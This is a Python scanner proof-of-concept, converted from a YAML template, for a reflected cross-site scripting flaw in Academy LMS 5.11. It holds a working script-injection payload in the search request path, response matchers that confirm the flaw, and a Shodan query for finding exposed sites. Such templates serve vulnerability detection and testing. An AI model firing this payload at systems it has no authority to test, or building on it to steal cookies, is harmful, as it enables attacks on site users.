# -*- coding: utf-8 -*-
# POC: Academy Learning Management System 5.11 - Cross-Site Scripting  [severity: medium]
# 源文件: academy-lms-xss.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'academy-lms-xss',
 'info': {'name': 'Academy Learning Management System 5.11 - Cross-Site Scripting',
          'author': 'arafatansari',
          'severity': 'medium',
          'description': 'Academy Learning Management System 5.11 contains a cross-site scripting '
                         'vulnerability via the Search parameter. An attacker can inject arbitrary '
                         'script in the browser of an unsuspecting user in the context of the '
                         'affected site. This can allow the attacker to steal cookie-based '
                         'authentication credentials and launch other attacks.\n',
          'reference': ['https://packetstormsecurity.com/files/170514/Academy-LMS-5.11-Cross-Site-Scripting.html',
                        'https://vulners.com/packetstorm/PACKETSTORM:170514'],
          'classification': {'cvss-metrics': 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N',
                             'cvss-score': 5.4,
                             'cwe-id': 'CWE-80'},
          'metadata': {'verified': True,
                       'max-request': 1,
                       'shodan-query': 'http.html:"Academy LMS"'},
          'tags': 'packetstorm,lms,academy,xss'},
 'http': [{'method': 'GET',
           'path': ['{{BaseURL}}/search?query=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word',
                         'part': 'body',
                         'words': ['<script>alert(document.domain)</script>', 'Academy LMS'],
                         'condition': 'and'},
                        {'type': 'word', 'part': 'header', 'words': ['text/html']},
                        {'type': 'status', 'status': [200]}]}]}
